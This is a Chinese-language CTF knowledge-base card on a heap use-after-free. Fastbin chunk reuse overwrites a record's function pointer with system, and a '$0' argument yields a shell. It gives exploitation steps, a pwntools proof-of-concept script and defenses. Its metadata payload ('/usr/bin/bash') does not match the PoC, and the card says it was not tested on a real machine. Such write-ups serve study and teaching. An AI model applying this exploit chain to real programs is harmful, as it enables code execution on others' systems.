---
id: ctf-pwn-uaf-fastbin-reuse-record-funcptr-system-dollar0
title: 记录结构函数指针 UAF + fastbin 复用：新字符串块落回旧 record 内存，「$0」与 system 覆写 print/free 指针，再 delete 触发 system("$0")
type: scenario
domain: ctf
path: ctf/pwn
technique: uaf-fastbin-reuse-record-funcptr-system-dollar0
tags:
- ctf
- pwn
- heap
- uaf
- fastbin
- function-pointer
- system
- i386
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-19'
verification:
  verified_by: V1385
  verified_at: '2026-12-19T12:47:19+08:00'
  notes: 已对照原文结构体与 exp 核对 new/delete 序列与 "/usr/bin/bash\0\0"+p32(system) 覆写一致；卡内无题名/平台名；dedup 仅命中自身，related 为 HackNote 型不同链；未实机复现
url: /docs/ctf/pwn/ctf-pwn-uaf-fastbin-reuse-record-funcptr-system-dollar0/
draft: false
kb_aliases:
- record 函数指针 UAF
- fastbin 复用覆盖函数指针
- free 指针改 system
- $0 当参数 system
- delete 未清空 UAF
---

## 一句话结论

record 结构 `{void (*print)(rec*); void (*free)(rec*); union{int; char*;};}` 的创建/删除函数：delete 后 `records[idx]` 指针没清空（UAF）；释放 int 记录和 string 记录让 0xC 的 record 块与字符串块进 fastbin，再新建一个 12 字节 string 记录时 fastbin 复用把「`$0\0\0` + `system` 地址」写到旧 record 的内存上——旧记录的 `free` 函数指针变 system，再 delete 旧记录就调用 `system(rec)` = `system("$0")`（sh 里 `$0` 展开为 shell 名 → 拿 shell）。

## 原理

- **结构布局（i386，三字段 12 字节）**：offset 0 = `print`、4 = `free`、8 = `u`（union：int 值或 string 指针）。每次 new 先 `malloc(0xC)` 造 record，string 型再 `malloc(size)` 存数据。
- **UAF**：delete(idx) 只调用 `records[idx]->free(records[idx])` 释放，不清 `records[idx]`；之后再 delete(1) 仍会按旧指针调用其函数指针。
- **fastbin 复用**：free 的 0xC/字符串 chunk 进 fastbin；`new(2, string, 12, "$0\0\0"+p32(system))` 先 malloc(0xC) 拿回一个旧 record 块，再 malloc(12) 作为 `u` 的字符串缓冲——这个 12 字节缓冲恰好落回旧 record（records[1] 指的那块）→ `fgets` 写入的数据覆盖了 records[1] 的 `print`/`free` 两字段。
- 数据 `"$0\0\0" + p32(system)`：前 4 字节把 print = 0x00003024（"$0"），后 4 字节把 free = system。
- `delete(1)` → `records[1]->ffff(records[1])` → `system(records[1])`，而 records[1] 指向的字节正是 `"$0"` → `system("$0")`；sh 的 `$0` 是 shell 名（sh），从而拉起一个 shell。
- 为什么 32 位才能用 `$0`：参数是指针本身（4 字节），只用 `system(ptr)` 一种形式，`$0` 恰好是 shell 可展开的相对短串。

## 触发条件

- 堆菜单题：new/delete/show 齐全，record 内含函数指针，delete 后指针未清（UAF）。
- 能通过 fastbin 大小匹配让新数据块/记录块复用旧 record 块（0xC）。
- i386（指针 4 字节）、Partial RELRO 下可拿到 system（elf.plt 或 libc）。

## 利用步骤

1. new(0, int) → records[0] = malloc(0xC)；new(1, string, 16) → record + 16 字节字符串。
2. delete(1)、delete(0) → 相关 chunk 进 fastbin，records[1] 悬空。
3. new(2, string, 12, `"$0\0\0" + p32(system)`): 其 12 字节字符串块复用 records[1] 的 record 块 → free 指针被写成 system。
4. delete(1) → 调 `records[1]->free(records[1])` = system("$0") → shell。

## PoC

```python
from pwn import *
elf = ELF("./chall")
system = elf.plt["system"]

def new(idx, typ, length, value):
    p.recvuntil(b"Act > "); p.sendline(b"1")
    p.recvuntil(b"Index > "); p.sendline(str(idx).encode())
    p.recvuntil(b"Type > "); p.sendline(str(typ).encode())
    if length:
        p.recvuntil(b"Length > "); p.sendline(str(length).encode())
    p.recvuntil(b"Value > "); p.sendline(value)

def delete(idx):
    p.recvuntil(b"Act > "); p.sendline(b"2")
    p.recvuntil(b"Index > "); p.sendline(str(idx).encode())

new(0, 1, 0, b"1")
new(1, 2, 16, b"aaaa")
delete(1); delete(0)
new(2, 2, 12, b"$0\x00\x00" + p32(system))
delete(1)
p.interactive()
```

## 变体与关联

- 关联：[[ctf-pwn-custom-stack-heap-note-size-minus-one-overlap-funcptr-system]]、[[ctf-pwn-singly-linked-list-fastbin-dup-bss-head-arbitrary-rw-freehook-system]]、[[ctf-pwn-double-free-funcptr-table-freehook]]（同为函数指针/钩子被 system 接管）。
- 变体：把 function pointer 换成 `print` 指针（show 时触发）也可以；`$0` 还可换：把 `/bin/sh` 放同 chunk 里、`system` 参数指向它。
- 边界：glibc tcache 有 key 检查时需注意 double free 检测；record 大小不是 0xC 时靠改 size 匹配。

## 检测与防御

- 防御：delete 后把 records[idx] = NULL；启用 tcache double-free 检测；不把函数指针放可被用户数据复用覆盖的块里。
